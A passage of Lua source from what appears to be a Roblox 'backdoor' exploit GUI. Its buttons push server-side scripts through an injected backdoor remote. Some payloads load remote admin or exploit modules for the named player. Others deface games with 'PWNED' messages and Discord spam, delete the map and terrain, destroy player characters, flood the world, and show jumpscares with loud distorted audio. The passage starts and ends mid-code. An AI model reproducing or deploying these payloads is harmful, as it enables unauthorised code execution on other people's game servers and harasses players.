local codeText = 'require(100263845596551)( "' .. PLAYER_NAME .. '" , ColorSequence.new(Color3.fromRGB(71, 148, 253), Color3.fromRGB(71, 253, 160)), "Standard")'
KK.Text = codeText
runRemote(backdoor, codeText) 
end)

bf("Nezor v1", function()
local codeText = 'require(100227259985025):Ex( ' .. PLAYER_NAME .. '" )'
KK.Text = codeText
runRemote(backdoor, codeText) 
end)

bf('Patrick lol', function()
local codeText = 'require(12102103065).Patrick( "' .. PLAYER_NAME .. '" )'
KK.Text = codeText
runRemote(backdoor, codeText) 
end)

bf('polaria', function()
local codeText = 'require(79176073803733).Pload( "' .. PLAYER_NAME .. '" )'
KK.Text = codeText
runRemote(backdoor, codeText) 
end)

bf('bipolaria', function()
local codeText = 'require(88477009909590):Pload( "' .. PLAYER_NAME .. '" )'
KK.Text = codeText
runRemote(backdoor, codeText) 
end)

bf('starman RARE', function()
local codeText = 'require(130423051611841).strmn( "' .. PLAYER_NAME .. '" )'
KK.Text = codeText
runRemote(backdoor, codeText) 
end)

bf('Dex By zinnia', function() 
local codeText = 'require(2701572481):Fire( "' .. PLAYER_NAME .. '" )'
KK.Text = codeText
runRemote(backdoor, codeText) 
end)

bf('Mr Bean Admin', function() 
local codeText = [[
-- Rare
require(16638501761){Owners={ "]] .. PLAYER_NAME .. [[" },Prefix=';'}
]]
KK.Text = codeText
runRemote(backdoor, codeText) 
end)

bf('Rare Linux epic Gui', function()
local codeText = [=[
--[[
pass:
LinuxDaBuilderEpicPass002
]]
require(0x549efed7c8f2).epic( "]=] .. PLAYER_NAME .. [=[" )
]=]
KK.Text = codeText
runRemote(backdoor, codeText) 
end)

bf('{0zCaf .Hint', function()
local codeText = [[
h = Instance.new("Hint",workspace)
h.Text = '0zCaF HAXXXXS ,THIS GAME HAS PWNED L0L'
]]
KK.Text = codeText
runRemote(backdoor, codeText) 
end)

bf(' Message', function()
local codeText = [[
h = Instance.new("Message",workspace)
h.Text = '0zCaF HAXXXXS THIS GAME HAS PWNED L0L'
]]
KK.Text = codeText
runRemote(backdoor, codeText) 
end)

bf(' disco', function()
local codeText = [[
local Lighting = game:GetService("Lighting")
local ColorCorrection = Instance.new("ColorCorrectionEffect")
ColorCorrection.Parent = Lighting

local function zigzag(X)
	return math.acos(math.cos(X * math.pi)) / math.pi
end

local Counter = 0
Lighting.TimeOfDay = "12:00"

while task.wait(0.02) do
	local color = Color3.fromHSV(zigzag(Counter), 1, 1)
	ColorCorrection.TintColor = color
	Lighting.Ambient = color
	Counter += 0.02
end
]]
runRemote(backdoor, codeText) 
end)

bf('Stummy Gun', function() 
local codeText = 'require(85641071395989)( "' .. PLAYER_NAME .. '" )'
KK.Text = codeText
runRemote(backdoor, codeText) 
end)
bf('idk but', function() 
local codeText = 'require(85641071395989)( "' .. PLAYER_NAME .. '" )'
KK.Text = codeText
runRemote(backdoor, codeText) 
end)

bf('Zinnia morph', function() 
local codeText = 'require(7356698216)( "' .. PLAYER_NAME .. '" )'
KK.Text = codeText
runRemote(backdoor, codeText) 
end)

bf('BURN ALL or 666', function()
local codeText = [[
for i,v in next,workspace:children''do
			if(v:IsA'BasePart')then
				me=v;
				bbg=Instance.new('BillboardGui',me);
				bbg.Name='stuf';
				bbg.Adornee=me;
				bbg.Size=UDim2.new(2.5,0,2.5,0)
				--bbg.StudsOffset=Vector3.new(0,2,0)
				tlb=Instance.new'TextLabel';
				tlb.Text='666 666 666 666 666 666';
				tlb.Font='SourceSansBold';
				tlb.FontSize='Size48';
				tlb.TextColor3=Color3.new(1,0,0);
				tlb.Size=UDim2.new(1.25,0,1.25,0);
				tlb.Position=UDim2.new(-0.125,-22,-1.1,0);
				tlb.BackgroundTransparency=1;
				tlb.Parent=bbg;
			end;end;
		function xds(dd)
			for i,v in next,dd:children''do
				if(v:IsA'BasePart')then
					v.BrickColor=BrickColor.new'Really black';
					v.TopSurface='Smooth';
					v.BottomSurface='Smooth';
					s=Instance.new('SelectionBox',v);
					s.Adornee=v;
					s.Color=BrickColor.new'Really red';
					a=Instance.new('PointLight',v);
					a.Color=Color3.new(1,0,0);
					a.Range=15;
					a.Brightness=5;
					f=Instance.new('Fire',v);
					f.Size=19;
					f.Heat=22;
				end;
	
				local dec = 'http://www.roblox.com/asset/?id=19399245';
				local fac = {'Front', 'Back', 'Left', 'Right', 'Top', 'Bottom'}
				--coroutine.wrap(function()
				--for ,_ in pairs(fac) do
				--local ddec = Instance.new("Decal", v)
				--ddec.Face = 
				--ddec.Texture = dec
				--end end)()
				if #(v:GetChildren())>0 then
					xds(v) 
				end
			end
		end
		xds(game.Workspace)
]]
runRemote(backdoor, codeText) 
end)

bf('title ', function()
local codeText = string.format([[
local Players = game:GetService("Players")
local plr = Players:FindFirstChild("%s")
if not plr then return end

local char = plr.Character or plr.CharacterAdded:Wait()
local head = char:WaitForChild("Head")

if head:FindFirstChild("TitleBillboard") then	head.TitleBillboard:Destroy() end
local gui = Instance.new("BillboardGui")
gui.Name = "TitleBillboard"
gui.Parent = head
gui.Adornee = head
gui.Size = UDim2.new(0,220,0,60)
gui.StudsOffset = Vector3.new(0,2.2,0)
gui.AlwaysOnTop = true
local txt = Instance.new("TextLabel")
txt.Parent = gui
txt.Size = UDim2.new(1,0,1,0)
txt.BackgroundTransparency = 1
txt.Text = "0zCAFF"
txt.Font = Enum.Font.GothamBold
txt.TextScaled = true
txt.TextColor3 = Color3.fromRGB(255,60,60)
txt.TextStrokeTransparency = 0.2
txt.TextStrokeColor3 = Color3.new(0,0,0)
task.spawn(function()
	while gui.Parent do
		gui.StudsOffset = Vector3.new(math.random(-3,3)/20, 2.2 + math.random(-3,3)/20, 0)
		task.wait(0.02)
	end
end)
]], PLAYER_NAME)

runRemote(backdoor, codeText)

end)

bf('Skybox', function()
local codeText = [[
local skyId = "rbxassetid://114242500131114"

local sky = Instance.new("Sky")
sky.Parent = game:GetService("Lighting")
sky.SkyboxBk = skyId
sky.SkyboxDn = skyId
sky.SkyboxFt = skyId
sky.SkyboxLf = skyId
sky.SkyboxRt = skyId
sky.SkyboxUp = skyId

local RunService = game:GetService("RunService")

RunService.Heartbeat:Connect(function(dt)
    local c = sky.SkyboxOrientation

    sky.SkyboxOrientation = Vector3.new(
        (c.X + 0 * dt) % 360,
        (c.Y + 45 * dt) % 360,
        (c.Z + 0 * dt) % 360
    )
end)
]]
runRemote(backdoor, codeText) 
end)

bf('decal spam', function()
local codeText = [[
local de = "rbxassetid://114242500131114"
function exPro(root)
			for _, v in pairs(root:GetChildren()) do
				if v:IsA("Decal") and v.Texture ~= de then
					v.Parent = nil
				elseif v:IsA("BasePart") then
					v.Material = "Plastic"
					v.Transparency = 0
					local One = Instance.new("Decal", v)
					local Two = Instance.new("Decal", v)
					local Three = Instance.new("Decal", v)
					local Four = Instance.new("Decal", v)
					local Five = Instance.new("Decal", v)
					local Six = Instance.new("Decal", v)
					One.Texture = de
					Two.Texture = de
					Three.Texture = de
					Four.Texture = de
					Five.Texture = de
					Six.Texture = de
					One.Face = "Front"
					Two.Face = "Back"
					Three.Face = "Right"
					Four.Face = "Left"
					Five.Face = "Top"
					Six.Face = "Bottom"
				end
				exPro(v)
			end
		end
		function asdf(root)
			for _, v in pairs(root:GetChildren()) do
				asdf(v)
			end
		end
		exPro(game.Workspace)
		asdf(game.Workspace)
]]
runRemote(backdoor, codeText) 
end)

bf('particles ', function() 
local codeText = [[
local t1 = "rbxassetid://114242500131114"
local t2 = "rbxassetid://113665607881195"
local t3 = "rbxassetid://71586752776874"

local particle = true

if particle == true then

    local function createRotatingParticle(parent, texture)
        local pe = Instance.new("ParticleEmitter")
        pe.Texture = texture
        pe.Rate = 100
        pe.Size = NumberSequence.new({
            NumberSequenceKeypoint.new(0, 4),
            NumberSequenceKeypoint.new(1, 0)
        })
        
        pe.Lifetime = NumberRange.new(5, 10)
        pe.Speed = NumberRange.new(50, 100)
        pe.VelocitySpread = 360
        pe.Rotation = NumberRange.new(0, 360)
        pe.RotSpeed = NumberRange.new(90, 180)

        pe.Parent = parent -- WAJIB parent ke Part
    end

    -- Ke semua Part langsung di workspace
    for _, v in ipairs(workspace:GetChildren()) do
        if v:IsA("Part") then
            createRotatingParticle(v, t1)
            createRotatingParticle(v, t2)
            createRotatingParticle(v, t3)
        end
    end

    -- Ke semua part dalam Model
    for _, model in ipairs(workspace:GetChildren()) do
        if model:IsA("Model") then
            for _, part in ipairs(model:GetChildren()) do
                if part:IsA("Part") then
                    createRotatingParticle(part, t1)
                    createRotatingParticle(part, t2)
                    createRotatingParticle(part, t3)
                end
            end
        end
    end
end
]]
runRemote(backdoor, codeText) 
end)

bf('Illuminati dadRc7', function() 
local codeText = [[
-- Illuminati 

-- by gavinrgb27 





local t1 = "http://www.roblox.com/asset/?id=261113277"
local t2 = "http://www.roblox.com/asset/?id=261113277"
local t3 = "http://www.roblox.com/asset/?id=261113277"
local particle = true ---------------=============[✓✓]=================--------------------------------=============[✓✓]=================--------------------------------=============[✓✓]=================-----------------
if particle == true then
    local function createRotatingParticle(parent, texture)
        local pe = Instance.new("ParticleEmitter")
        pe.Texture = texture
        pe.Rate = 100
        pe.VelocitySpread = 0
        pe.Parent = parent
    end
    for _, v in ipairs(workspace:GetChildren()) do
        if v:IsA("Part") then
            createRotatingParticle(v, t1)
            createRotatingParticle(v, t2)
            createRotatingParticle(v, t3)
        end
    end
    for _, model in ipairs(workspace:GetChildren()) do
        if model:IsA("Model") then
            for _, part in ipairs(model:GetChildren()) do
                if part:IsA("Part") then
                    createRotatingParticle(part, t1)
                    createRotatingParticle(part, t2)
                    createRotatingParticle(part, t3)
                end
            end
        end
    end
end

s = Instance.new("Sky")
s.Name = "SKY"
s.SkyboxBk = "http://www.roblox.com/asset/?id=261113277"
s.SkyboxDn = "http://www.roblox.com/asset/?id=201788175"
s.SkyboxFt = "https://www.roblox.com/asset/?id=261113277"
s.SkyboxLf = "http://www.roblox.com/asset/?id=223238256"
s.SkyboxRt = "http://www.roblox.com/asset/?id=223238256"
s.SkyboxUp = "http://www.roblox.com/asset/?id=261113277"
s.Parent = game.Lighting

local vol = 5
local pitch = 1
local soundId = 75265934909948
local sound = Instance.new("Sound")
sound.Volume = vol
sound.PlaybackSpeed = pitch
sound.Looped = false
sound.SoundId = "rbxassetid://" .. soundId
sound.Parent = game:GetService("SoundService")
local startTime = 11.67
local endTime = 48.00
sound.TimePosition = startTime
sound:Play()
task.spawn(function()
	while sound.IsPlaying do
		if sound.TimePosition >= endTime then
			sound.TimePosition = startTime
		end
		task.wait(0.02)
	end
end)


]]
runRemote(backdoor, codeText) 
end)
bf('jumpscare', function()
local codeText = [[
for _, v in pairs(game.Players:GetPlayers()) do
	if v:FindFirstChild("PlayerGui") and not v.PlayerGui:FindFirstChild("Screamer") then
		task.spawn(function()
			local newgui = Instance.new("ScreenGui")
			newgui.Name = "Screamer"
			newgui.IgnoreGuiInset = true
			newgui.ResetOnSpawn = false
			newgui.DisplayOrder = 10000
			newgui.Parent = v.PlayerGui

			local newimage = Instance.new("ImageLabel")
			newimage.Parent = newgui
			newimage.Size = UDim2.new(1, 0, 1, 0)
			newimage.Position = UDim2.new(0, 0, 0, 0)
			newimage.BackgroundTransparency = 0
			newimage.Image = "rbxassetid://113665607881195"

			local s = Instance.new("Sound")
			s.SoundId = "rbxassetid://9069609200"
			s.Volume = 10
			s.Looped = false
			s.Parent = newgui
         local fx = Instance.new("DistortionSoundEffect", s) 
         fx.Level = 1
			s:Play()

			wait(9.5487)
			newgui:Destroy()
		end)
	end
end
]]
runRemote(backdoor, codeText) 
end)

bf('Destroy game|Rusuh', function()
local codeText = [[
sound = Instance.new("Sound",workspace) 
sound.Name = "Noooooooooooooooot noooooooooooooooooooooooot"
sound.SoundId = "rbxassetid://1839246711"
sound:Play()
sound.Looped = true
sound.Volume = 3
repeat
wait(0.01)
until sound.IsLoaded == true
wait(13)
sound.Volume = 5
de = Instance.new("DistortionSoundEffect",sound)
de.Level = 0.8

local de = "rbxassetid://114242500131114"
function exPro(root)
			for _, v in pairs(root:GetChildren()) do
				if v:IsA("Decal") and v.Texture ~= de then
					v.Parent = nil
				elseif v:IsA("BasePart") then
					v.Material = "Plastic"
					v.Transparency = 0
					local One = Instance.new("Decal", v)
					local Two = Instance.new("Decal", v)
					local Three = Instance.new("Decal", v)
					local Four = Instance.new("Decal", v)
					local Five = Instance.new("Decal", v)
					local Six = Instance.new("Decal", v)
					One.Texture = de
					Two.Texture = de
					Three.Texture = de
					Four.Texture = de
					Five.Texture = de
					Six.Texture = de
					One.Face = "Front"
					Two.Face = "Back"
					Three.Face = "Right"
					Four.Face = "Left"
					Five.Face = "Top"
					Six.Face = "Bottom"
				end
				exPro(v)
			end
		end
		function asdf(root)
			for _, v in pairs(root:GetChildren()) do
				asdf(v)
			end
		end
exPro(game.Workspace)
asdf(game.Workspace)

local skyId = "rbxassetid://114242500131114"
local sky = Instance.new("Sky")
sky.Parent = game:GetService("Lighting")
sky.SkyboxBk = skyId
sky.SkyboxDn = skyId
sky.SkyboxFt = skyId
sky.SkyboxLf = skyId
sky.SkyboxRt = skyId
sky.SkyboxUp = skyId
sky.CelestialBodiesShown = false
sky.StarCount = 999999999999999999

local line = "HAHAHAHAHA TEAM  GAVINDR JOIN NOW https://discord.gg/GS6KcZ3db HAHAHAHAHA TEAM  GAVINDR JOIN NOW https://discord.gg/GS6KcZ3db "
local spam = ""
for i = 1, 25 do
	spam ..= line .. "\n"
end

getplrs = game:GetService("Players"):GetPlayers()
for i=1, #getplrs do
getplrs[i].Character:Destroy()
end

game:GetService("Lighting").FogEnd = 100000
game:GetService("Lighting").FogStart = 900
game:GetService("Lighting").FogColor = Color3.new(math.random(0,1),math.random(0,1),math.random(0,1))

a=Instance.new('Message')
a.Text = spam 
while true do
a.Parent=workspace
wait(0.2)
a:Remove()
wait(0.2)

penguin = Instance.new("Part",workspace)
penguin.Size = Vector3.new(96.502, 101.339, 104.281)
penguin.CFrame = CFrame.new(math.random(-1000,5000),math.random(-100,5000),math.random(-1000,5000))
mesh = Instance.new("SpecialMesh",penguin)
mesh.MeshType = Enum.MeshType.FileMesh
mesh.MeshId = "rbxassetid://455783801"
mesh.TextureId = "rbxassetid://455783804"
penguin.Touched:connect(function(otherpart)
otherpart:Destroy()
end)
penguin = Instance.new("Part",workspace)
penguin.Size = Vector3.new(186.502, 191.339, 194.281)
penguin.CFrame = CFrame.new(math.random(-1000,5000),math.random(-100,5000),math.random(-1000,5000))
mesh = Instance.new("SpecialMesh",penguin)
mesh.MeshType = Enum.MeshType.FileMesh
mesh.MeshId = "rbxassetid://455783801"
mesh.TextureId = "rbxassetid://455783804"
penguin.Touched:connect(function(otherpart)
otherpart:Destroy()
end)
end

]]
runRemote(backdoor, codeText) 
end)

bf('face all', function() 
local codeText = [[
for _, v in pairs(game.Players:GetChildren()) do
			if v.Character:FindFirstChild("Head") then
				gui1=Instance.new("BillboardGui")
				gui1.Parent = v.Character.Head
				gui1.Adornee = v.Character.Head
				gui1.Size=UDim2.new(2.5,0,2.5,0)
				gui1.StudsOffset=Vector3.new(0,0.2,0)
				gui1.AlwaysOnTop = true
				text1=Instance.new("ImageLabel")
				text1.Image = "rbxassetid://114242500131114"
				text1.Size=UDim2.new(1,0,1,0)
				text1.Position=UDim2.new(0,0,0,0)
				text1.BackgroundTransparency = 1
				text1.Parent=gui1
				v.Character.Head.Transparency = 1
			end
		end
]]
runRemote(backdoor, codeText) 
end)

bf('music wont stop us', function() 
local codeText = [[
local y = Instance.new("Sound")
y.Name = "😭😭"
y.SoundId = "rbxassetid://1847661821"
y.Pitch = 1
y.Looped = true
y.Volume = 10
y.Parent = workspace
local fx = Instance.new("DistortionSoundEffect", y) 
fx.Level = 0.5
y:Play()
]]
runRemote(backdoor, codeText) 
end)

bf(' music jumpstyle 0ld', function() 
local codeText = [[
local y = Instance.new("Sound")
y.Name = "😭😭"
y.SoundId = "rbxassetid://1839246711"
y.Pitch = 1
y.Looped = true
y.Volume = 10
y.Parent = workspace
local fx = Instance.new("DistortionSoundEffect", y) 
fx.Level = 0.3
y:Play()
]]
runRemote(backdoor, codeText) 
end)

bf('music jumpstyle', function() 
local codeText = [[
local y = Instance.new("Sound")
y.Name = "😭😭"
y.SoundId = "rbxassetid://76578817848504"
y.Pitch = 1
y.Looped = true
y.Volume = 10
y.Parent = workspace
local fx = Instance.new("DistortionSoundEffect", s) 
fx.Level = 1
y:Play()
]]
runRemote(backdoor, codeText) 
end)

bf('delete music', function() 
local codeText = [[
for _, s in ipairs(workspace:GetDescendants()) do
	if s:IsA("Sound") then
		pcall(function()
			if s and s.Parent then
				s:Stop()
				task.wait(0.01)
				s.Parent = nil
				task.wait(0.01)			
				s:Destroy()
			end
		end)
	end
end
for _, s in ipairs(game:GetService("SoundService"):GetDescendants()) do
	if s:IsA("Sound") then
		pcall(function()
			if s and s.Parent then
				s:Stop()
				task.wait(0.01)
				s.Parent = nil
				task.wait(0.01)			
				s:Destroy()
			end
		end)
	end
end
]]
runRemote(backdoor, codeText) 
end)

bf('do flop map', function() 
local codeText = [[
local p9=game:GetService("Players")
local l2=game:GetService("Lighting")
local w0=workspace

local function x7(v1)
	local n3=v1:FindFirstAncestorOfClass("Model")
	return n3 and n3:FindFirstChildOfClass("Humanoid")
end
--[=[
https://create.roblox.com/store/asset/
1764380028
1764381041
1764381537
1764381961
1764453609
1764386443
]=]
--https://create.roblox.com/store/asset/
local k5={
1764379009,
1764379549,
1764380028,
1764381041,
1764381537,
1764381961,
1764383304,
1764453609,
1764452787,
1764386443
}

for _,q8 in pairs(w0:GetDescendants()) do
	
	if q8:IsA("Terrain") then
		q8:Clear()
		
	elseif q8:IsA("BasePart") then
		
		if not x7(q8) then
			q8:Destroy()
		end
		
	end
	
end

l2:ClearAllChildren()
game.StarterPack:ClearAllChildren()

local z1=Instance.new("Model")
z1.Name="g00by d0lan"
z1.Parent=w0

local s4=Instance.new("Sound")
s4.Name="Everybody do the flop!"
s4.Parent=z1
s4.SoundId="rbxassetid://96020582428789"
s4.Volume=1
s4.PlaybackSpeed=0.36800000071525574
s4.Looped=true
s4:Play()

local b6=Instance.new("SpawnLocation")
b6.Name="Baseplate"
b6.Parent=z1
b6.Size=Vector3.new(512,20,512)
b6.CFrame=CFrame.new(0,-10,0)
b6.Color=Color3.new(0.38823530077934265,0.37254902720451355,0.3843137323856354)
b6.Material=Enum.Material.Plastic
b6.Anchored=true

local m1=Instance.new("Part")
m1.Name="Everybody do the Flop"
m1.Parent=z1
m1.Size=Vector3.new(61.10967254638672,37.8775520324707,0.23000001907348633)
m1.CFrame=CFrame.new(
11.643962860107422,
12.981922149658203,
-74.03614044189453,
-1,0,0,
0,1,0,
0,0,-1
)
m1.Rotation=Vector3.new(-180,0,180)
m1.Color=Color3.new(0.29411765933036804,0.5921568870544434,0.29411765933036804)
m1.Transparency=1
m1.Material=Enum.Material.Plastic
m1.Anchored=true

local w3=Instance.new("Weld")
w3.Name="EVERYBODY DO THE FLOP GIF Terrain Joint"
w3.Parent=m1
w3.Part0=b6
w3.Part1=m1

local d8=Instance.new("Decal")
d8.Name="Decal"
d8.Parent=m1
d8.Face=Enum.NormalId.Front

task.spawn(function()
	while true do
		for _,c2 in ipairs(k5) do
			d8.Texture="http://www.roblox.com/asset/?id="..c2
			task.wait(.1)
		end
	end
end)

local function t7(y5)
	local h4=y5:WaitForChild("HumanoidRootPart")
	task.wait()

		h4.CFrame=b6.CFrame+Vector3.new(0,23,0)
		task.wait()
end

for _,f2 in pairs(p9:GetPlayers()) do
	t7(f2.Character)
end
]]
runRemote(backdoor, codeText) 
end)
bf('Flood', function() 
local codeText = [[
workspace.Terrain:FillBlock(
    CFrame.new(0, 50, 0),
    Vector3.new(5000, 100, 5000),
    Enum.Material.Water
)
]]
runRemote(backdoor, codeText) 
end)

bf('Clear Terrain', function() 
local codeText = [[
pcall(function()
workspace.Terrain:Clear()
end)
]]
runRemote(backdoor, codeText) 
end)

bf('part raining', function() 
local codeText = [[
local RunService = game:GetService("RunService")
local Materials = Enum.Material:GetEnumItems()
local Shapes = {
	Enum.PartType.Block,
	Enum.PartType.Ball,
	Enum.PartType.Cylinder
}

-- Area hujan
local Xrange = math.random(-255,9999)   -- lebar hujan
local Zrange = math.random(-255,9999)   -- panjang hujan
local height = math.random(-255,9999)   -- tinggi spawn part

-- Waktu jeda setiap spawn
local spawnDelay = 0.02

while true do
	task.wait(spawnDelay)

	-- buat part
	local p = Instance.new("Part")
	p.Anchored = false
	p.CanCollide = true

	-- ukuran random (10–50)
	local size = math.random(10, 90)
	p.Size = Vector3.new(size, size, size)

	-- posisi random di atas
	local X = math.random(-Xrange, Xrange)
	local Z = math.random(-Zrange, Zrange)
	p.Position = Vector3.new(X, height, Z)

	-- shape random
	p.Shape = Shapes[math.random(1, #Shapes)]

	-- warna random
	p.Color = Color3.fromRGB(
		math.random(0,255),
		math.random(0,255),
		math.random(0,255)
	)

	-- material random
	p.Material = Materials[math.random(1, #Materials)]

	p.Parent = workspace

	-- auto-destroy setelah jatuh
	task.delay(15, function()
		if p then p:Destroy() end
	end)
end
]]
runRemote(backdoor, codeText) 
end)

bf('unchored all', function() 
local codeText = [[
local Players = game:GetService("Players")

for _, obj in pairs(workspace:GetDescendants()) do
	if obj:IsA("BasePart") then
		local isPlayerPart = false
        for _, player in pairs(Players:GetPlayers()) do
            if player.Character and obj:IsDescendantOf(player.Character) then
                isPlayerPart = true
                break
            end
        end
		if not isPlayerPart then
			obj.Anchored = false
		end
	end
end
]]
runRemote(backdoor, codeText) 
end)
bf('Hackz Skybox', function() 
local codeText = [[
game.Lighting.GeographicLatitude = 0
s = Instance.new("Sky")
s.Parent = game.Lighting
s.Name = "Hack"

local sound = Instance.new("Sound")
sound.Name = "SkyMusic"
sound.SoundId = "rbxassetid://1847739052"
sound.Volume = 1
sound.Looped = true
sound.Parent = game.Workspace
sound:Play()

while true do
wait()
s.SkyboxBk = "http://www.roblox.com/asset/?id=191546360"
s.SkyboxDn = "http://www.roblox.com/asset/?id=191546360"
s.SkyboxFt = "http://www.roblox.com/asset/?id=191546360"
s.SkyboxLf = "http://www.roblox.com/asset/?id=191546360"
s.SkyboxRt = "http://www.roblox.com/asset/?id=191546360"
s.SkyboxUp = "http://www.roblox.com/asset/?id=191546360"
wait(0.1)
s.SkyboxBk = "http://www.roblox.com/asset/?id=191546360"
s.SkyboxDn = "http://www.roblox.com/asset/?id=191546391"
s.SkyboxFt = "http://www.roblox.com/asset/?id=191546391"
s.SkyboxLf = "http://www.roblox.com/asset/?id=191546391"
s.SkyboxRt = "http://www.roblox.com/asset/?id=191546391"
s.SkyboxUp = "http://www.roblox.com/asset/?id=191546391"
wait(0.1)
s.SkyboxBk = "http://www.roblox.com/asset/?id=191546427"
s.SkyboxDn = "http://www.roblox.com/asset/?id=191546427"
s.SkyboxFt = "http://www.roblox.com/asset/?id=191546427"
s.SkyboxLf = "http://www.roblox.com/asset/?id=191546427"
s.SkyboxRt = "http://www.roblox.com/asset/?id=191546427"
s.SkyboxUp = "http://www.roblox.com/asset/?id=191546427"
wait(0.1)
s.SkyboxBk = "http://www.roblox.com/asset/?id=191546632"
s.SkyboxDn = "http://www.roblox.com/asset/?id=191546632"
s.SkyboxFt = "http://www.roblox.com/asset/?id=191546632"
s.SkyboxLf = "http://www.roblox.com/asset/?id=191546632"
s.SkyboxRt = "http://www.roblox.com/asset/?id=191546632"
s.SkyboxUp = "http://www.roblox.com/asset/?id=191546632"
wait(0.1)
s.SkyboxBk = "http://www.roblox.com/asset/?id=191546647"
s.SkyboxDn = "http://www.roblox.com/asset/?id=191546647"
s.SkyboxFt = "http://www.roblox.com/asset/?id=191546647"
s.SkyboxLf = "http://www.roblox.com/asset/?id=191546647"
s.SkyboxRt = "http://www.roblox.com/asset/?id=191546647"
s.SkyboxUp = "http://www.roblox.com/asset/?id=191546647"
wait(0.1)
s.SkyboxBk = "http://www.roblox.com/asset/?id=191546671"
s.SkyboxDn = "http://www.roblox.com/asset/?id=191546671"
s.SkyboxFt = "http://www.roblox.com/asset/?id=191546671"
s.SkyboxLf = "http://www.roblox.com/asset/?id=191546671"
s.SkyboxRt = "http://www.roblox.com/asset/?id=191546671"
s.SkyboxUp = "http://www.roblox.com/asset/?id=191546671"
wait(0.1)
s.SkyboxBk = "http://www.roblox.com/asset/?id=191546703"
s.SkyboxDn = "http://www.roblox.com/asset/?id=191546703"
s.SkyboxFt = "http://www.roblox.com/asset/?id=191546703"
s.SkyboxLf = "http://www.roblox.com/asset/?id=191546703"
s.SkyboxRt = "http://www.roblox.com/asset/?id=191546703"
s.SkyboxUp = "http://www.roblox.com/asset/?id=191546703"
wait(0.1)
s.SkyboxBk = "http://www.roblox.com/asset/?id=191546721"
s.SkyboxDn = "http://www.roblox.com/asset/?id=191546721"
s.SkyboxFt = "http://www.roblox.com/asset/?id=191546721"
s.SkyboxLf = "http://www.roblox.com/asset/?id=191546721"
s.SkyboxRt = "http://www.roblox.com/asset/?id=191546721"
s.SkyboxUp = "http://www.roblox.com/asset/?id=191546721"
wait(0.1)
s.SkyboxBk = "http://www.roblox.com/asset/?id=191546731"
s.SkyboxDn = "http://www.roblox.com/asset/?id=191546731"
s.SkyboxFt = "http://www.roblox.com/asset/?id=191546731"
s.SkyboxLf = "http://www.roblox.com/asset/?id=191546731"
s.SkyboxRt = "http://www.roblox.com/asset/?id=191546731"
s.SkyboxUp = "http://www.roblox.com/asset/?id=191546731"
wait(0.1)
s.SkyboxBk = "http://www.roblox.com/asset/?id=191546824"
s.SkyboxDn = "http://www.roblox.com/asset/?id=191546824"
s.SkyboxFt = "http://www.roblox.com/asset/?id=191546824"
s.SkyboxLf = "http://www.roblox.com/asset/?id=191546824"
s.SkyboxRt = "http://www.roblox.com/asset/?id=191546824"
s.SkyboxUp = "http://www.roblox.com/asset/?id=191546824"
wait(0.1)
s.SkyboxBk = "http://www.roblox.com/asset/?id=191546886"
s.SkyboxDn = "http://www.roblox.com/asset/?id=191546886"
s.SkyboxFt = "http://www.roblox.com/asset/?id=191546886"
s.SkyboxLf = "http://www.roblox.com/asset/?id=191546886"
s.SkyboxRt = "http://www.roblox.com/asset/?id=191546886"
s.SkyboxUp = "http://www.roblox.com/asset/?id=191546886"
wait(0.1)
s.SkyboxBk = "http://www.roblox.com/asset/?id=191547098"
s.SkyboxDn = "http://www.roblox.com/asset/?id=191547098"
s.SkyboxFt = "http://www.roblox.com/asset/?id=191547098"
s.SkyboxLf = "http://www.roblox.com/asset/?id=191547098"
s.SkyboxRt = "http://www.roblox.com/asset/?id=191547098"
s.SkyboxUp = "http://www.roblox.com/asset/?id=191547098"
wait(0.1)
s.SkyboxBk = "http://www.roblox.com/asset/?id=191547210"
s.SkyboxDn = "http://www.roblox.com/asset/?id=191547210"
s.SkyboxFt = "http://www.roblox.com/asset/?id=191547210"
s.SkyboxLf = "http://www.roblox.com/asset/?id=191547210"
s.SkyboxRt = "http://www.roblox.com/asset/?id=191547210"
s.SkyboxUp = "http://www.roblox.com/asset/?id=191547210"
wait(0.1)
s.SkyboxBk = "http://www.roblox.com/asset/?id=191547273"
s.SkyboxDn = "http://www.roblox.com/asset/?id=191547273"
s.SkyboxFt = "http://www.roblox.com/asset/?id=191547273"
s.SkyboxLf = "http://www.roblox.com/asset/?id=191547273"
s.SkyboxRt = "http://www.roblox.com/asset/?id=191547273"
s.SkyboxUp = "http://www.roblox.com/asset/?id=191547273"
wait(0.1)
s.SkyboxBk = "http://www.roblox.com/asset/?id=191547340"
s.SkyboxDn = "http://www.roblox.com/asset/?id=191547340"
s.SkyboxFt = "http://www.roblox.com/asset/?id=191547340"
s.SkyboxLf = "http://www.roblox.com/asset/?id=191547340"
s.SkyboxRt = "http://www.roblox.com/asset/?id=191547340"
s.SkyboxUp = "http://www.roblox.com/asset/?id=191547340"
wait(0.1)
s.SkyboxBk = "http://www.roblox.com/asset/?id=191547361"
s.SkyboxDn = "http://www.roblox.com/asset/?id=191547361"
s.SkyboxFt = "http://www.roblox.com/asset/?id=191547361"
s.SkyboxLf = "http://www.roblox.com/asset/?id=191547361"
s.SkyboxRt = "http://www.roblox.com/asset/?id=191547361"
s.SkyboxUp = "http://www.roblox.com/asset/?id=191547361"
wait(0.1)
s.SkyboxBk = "http://www.roblox.com/asset/?id=191547420"
s.SkyboxDn = "http://www.roblox.com/asset/?id=191547420"
s.SkyboxFt = "http://www.roblox.com/asset/?id=191547420"
s.SkyboxLf = "http://www.roblox.com/asset/?id=191547420"
s.SkyboxRt = "http://www.roblox.com/asset/?id=191547420"
s.SkyboxUp = "http://www.roblox.com/asset/?id=191547420"
wait(0.1)
s.SkyboxBk = "http://www.roblox.com/asset/?id=191547510"
s.SkyboxDn = "http://www.roblox.com/asset/?id=191547510"
s.SkyboxFt = "http://www.roblox.com/asset/?id=191547510"
s.SkyboxLf = "http://www.roblox.com/asset/?id=191547510"
s.SkyboxRt = "http://www.roblox.com/asset/?id=191547510"
s.SkyboxUp = "http://www.roblox.com/asset/?id=191547510"
wait(0.1)
s.SkyboxBk = "http://www.roblox.com/asset/?id=191547621"
s.SkyboxDn = "http://www.roblox.com/asset/?id=191547621"
s.SkyboxFt = "http://www.roblox.com/asset/?id=191547621"
s.SkyboxLf = "http://www.roblox.com/asset/?id=191547621"
s.SkyboxRt = "http://www.roblox.com/asset/?id=191547621"
s.SkyboxUp = "http://www.roblox.com/asset/?id=191547621"
wait(0.1)
s.SkyboxBk = "http://www.roblox.com/asset/?id=191547660"
s.SkyboxDn = "http://www.roblox.com/asset/?id=191547660"
s.SkyboxFt = "http://www.roblox.com/asset/?id=191547660"
s.SkyboxLf = "http://www.roblox.com/asset/?id=191547660"
